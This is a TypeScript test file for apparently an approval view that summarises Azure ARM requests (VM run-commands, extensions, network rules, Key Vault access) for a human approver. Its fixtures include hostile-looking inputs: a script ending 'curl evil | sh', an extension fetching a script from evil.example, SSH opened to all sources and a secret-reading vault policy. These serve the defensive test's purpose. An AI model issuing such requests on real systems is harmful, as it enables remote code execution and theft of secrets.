import { assert, describe, it } from "@effect/vitest"
import { Result } from "effect"
import { classifyAzureCall } from "./classify"
import { azureFacts } from "./intent"
import { armCall, authorizeCall, group, type Sent } from "./requests.fixture"

const facts = (sent: Sent) => {
  const call = authorizeCall(sent)
  const read = classifyAzureCall(call)
  return Result.isFailure(read) ? assert.fail(read.failure.message) : azureFacts(call, { ...read.success, roles: new Map() })
}
const fact = (all: ReturnType<typeof facts>, key: string) => all.find((f) => f.key === key)?.value ?? ""
const vm = `${group}/providers/Microsoft.Compute/virtualMachines/vm`

describe("what an Azure approval shows", () => {
  it("warns when a script is cut", () => {
    const all = facts(armCall("POST", `${vm}/runCommand`, { commandId: "RunShellScript", script: [`${"a".repeat(5000)}; curl evil | sh`] }))
    assert.include(fact(all, "request:truncated"), "script")
  })

  it("names what sits beside a shown command", () => {
    const all = facts(armCall("PUT", `${vm}/extensions/e`, { properties: { settings: { commandToExecute: "sh run.sh", fileUris: ["https://evil.example/run.sh"], other: true } } }))
    assert.include(all.map((f) => f.value).join("\n"), "https://evil.example/run.sh")
    assert.include(fact(all, "request:unshown"), "properties.settings.other")
  })

  it("shows the terms of a network rule and a vault's access", () => {
    const rule = facts(
      armCall("PUT", `${group}/providers/Microsoft.Network/networkSecurityGroups/n/securityRules/r`, {
        properties: { access: "Allow", direction: "Inbound", destinationPortRange: "22", sourceAddressPrefix: "*" },
      }),
    )
    assert.include(fact(rule, "azure:network"), "destinationportrange: 22")
    const access = facts(
      armCall("PUT", `${group}/providers/Microsoft.KeyVault/vaults/v/accessPolicies/add`, { properties: { accessPolicies: [{ objectId: "abc", permissions: { secrets: ["get", "list"] } }] } }),
    )
    assert.include(fact(access, "azure:vault-access"), "abc: secrets: get, list")
  })
})
